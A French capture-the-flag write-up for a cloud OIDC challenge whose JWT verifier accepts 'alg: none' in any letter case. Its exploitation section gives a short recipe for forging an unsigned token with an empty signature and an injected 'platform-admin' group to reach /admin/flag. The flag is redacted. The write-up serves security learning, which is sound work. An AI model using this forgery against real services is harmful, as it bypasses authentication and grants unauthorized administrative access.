> ⚠️ Brouillon rédigé a posteriori (depuis mes notes de résolution). Technique sûre ; le vrai flag est volontairement omis — à récupérer sur l'instance. Noms exacts d'endpoints/claims à confirmer sur le jeton invité.

# artifacts-oidc — writeup

**Catégorie :** cloud (façade d'auth OIDC) · créateurs *hibris* / *Clawd*
**Flag :** `NCTF{REDACTED}`

## Reconnaissance
Le service émet un `id_token` façon **OIDC (JWT HS256)** à tout visiteur, et réserve une zone d'administration à un groupe privilégié.

- Jeton invité : `GET /token` → renvoie un JWT dont le payload contient une claim `groups` (invité = groupe non privilégié).
- Cible : `GET /admin/flag` (zone admin) avec `Authorization: Bearer <token>` → exige que `groups` contienne **`platform-admin`**.

## Vulnérabilité
Le vérificateur **accepte `alg: none`** (JWT non signé) et son filtre d'algo est naïf : la casse est ignorée, donc `None` / `NONE` passent aussi. Résultat : **inutile de récupérer le secret HS256** — on signe « rien ».

## Exploitation
Forger un JWT `alg=none` à **3ᵉ segment vide** avec la claim privilégiée :

```
header  = base64url({"alg":"none","typ":"JWT"})
payload = base64url({"sub":"guest","groups":["platform-admin"]})
token   = header + "." + payload + "."        # signature vide
```

Puis `GET /admin/flag` avec `Authorization: Bearer <token>` → **200** + le flag.

(Script complet : voir `solve_oidc.py`.)

## Leçon
Sur tout challenge OIDC/JWT : **tester `alg=none` (+ variantes de casse) AVANT** de brute-forcer le secret HMAC. Lire d'abord le jeton invité pour copier la forme exacte des claims (`iss`, `aud`, `exp`, `groups`…), sinon le serveur rejette sur une autre claim que la signature.